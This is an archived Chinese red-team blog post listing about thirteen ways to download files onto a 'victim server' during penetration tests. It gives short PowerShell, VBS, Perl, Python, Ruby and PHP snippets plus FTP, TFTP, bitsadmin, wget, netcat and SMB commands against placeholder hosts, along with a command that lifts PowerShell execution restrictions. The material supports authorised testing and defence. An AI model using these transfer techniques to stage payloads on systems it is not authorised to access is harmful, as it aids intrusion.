---
title: 13种方式下载文件
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/13-ways-to-download-a-file.html
published_at: '2015-12-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- download
summary: 渗透测试过程中常常遇到需要将文件下载到受害者服务器上，这里介绍15种下载文件的方式，希望能帮助到你。 0x01 Powershell创建如下PSH脚本：12$p = New-Object System.Net.WebClient
  $p.DownloadFile("http://domain/file","C:%home...
license: 版权归原作者所有
content_hash: sha256:a92dd7179d8d3a3727cf1af987b97c6175c9d30859916f4f5982a145e589364e
---

> **原文标题**：13种方式下载文件
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/13-ways-to-download-a-file.html>
> **发布日期**：2015-12-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透测试过程中常常遇到需要将文件下载到受害者服务器上，这里介绍15种下载文件的方式，希望能帮助到你。

# 0x01 Powershell

创建如下PSH脚本：

```stylus
$p = New-Object System.Net.WebClient
$p.DownloadFile("http://domain/file","C:%homepath%file")
```

执行：

```stylus
PS C:> .test.ps1
```

如果Powershell禁止执行了，使用如下命令：

```dsconfig
C:>powershell set-executionpolicy unrestricted
```

## 0x02 Visual Basic

创建如下VBS脚本。

```vbnet
Set args = Wscript.Arguments
Url = "http://domain/file"
dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP")
dim bStrm: Set bStrm = createobject("Adodb.Stream")
xHttp.Open "GET", Url, False
xHttp.Send
with bStrm
    .type = 1 '
    .open
    .write xHttp.responseBody
    .savetofile " C:\%homepath%\file", 2 '
end with
```

执行：

```stata
C:>cscript test.vbs
```

## 0x03 Perl

脚本如下:

```d
#!/usr/bin/perl
use LWP::Simple;
getstore("http://domain/file", "file");
```

执行：

```elixir
root@kali:~# perl test.pl
```

## 0x04 Python

脚本如下：

```arduino
#!/usr/bin/python
import urllib2
u = urllib2.urlopen('http://domain/file')
localFile = open('local_file', 'w')
localFile.write(u.read())
localFile.close()
```

执行：

```elixir
root@kali:~# python test.py
```

## 0x05 Ruby

脚本如下：

```vim
#!/usr/bin/ruby
require 'net/http'
Net::HTTP.start("www.domain.com") { |http|
r = http.get("/file")
open("save_location", "wb") { |file|
file.write(r.body)
}
}
```

执行：

```elixir
root@kali:~# ruby test.rb
```

## 0x06 PHP

脚本如下：

```ruby
#!/usr/bin/php
<?php $data = @file("http://example.com/file");
$lf = "local_file";
$fh = fopen($lf, 'w');
fwrite($fh, $data[0]);
fclose($fh);
?>
```

执行：

```elixir
root@kali:~# php test.php
```

## 0x07 FTP

执行如下命令：

```awk
ftp 127.0.0.1 username password get file exit
```

## 0x08 TFTP

执行如下命令：

```cos
tftp -i host GET C:%homepath%file location_of_file_on_tftp_server
```

## 0x09 Bitsadmin

执行如下命令：

```gradle
bitsadmin /transfer n http://domain/file c:%homepath%file
```

## 0x10 Wget

执行如下命令：

```groovy
wget http://example.com/file
```

## 0x11 Netcat

attacker执行如下命令：

```stata
cat file | nc -l 1234
```

target执行：

```applescript
nc host_ip 1234 > file
```

## 0x12 Window 文件共享

使用如下命令:

```sql
net use x: \127.0.0.1\share /user:example.comuserID myPassword
```

## 0x13 记事本：

- 1. 打开记事本
- 2. 文件，打开
- 3. 在文件名处填入下载地址

![59FB2EB5-193E-4336-A443-C71ED3F568EA.png](./images/01.webp)
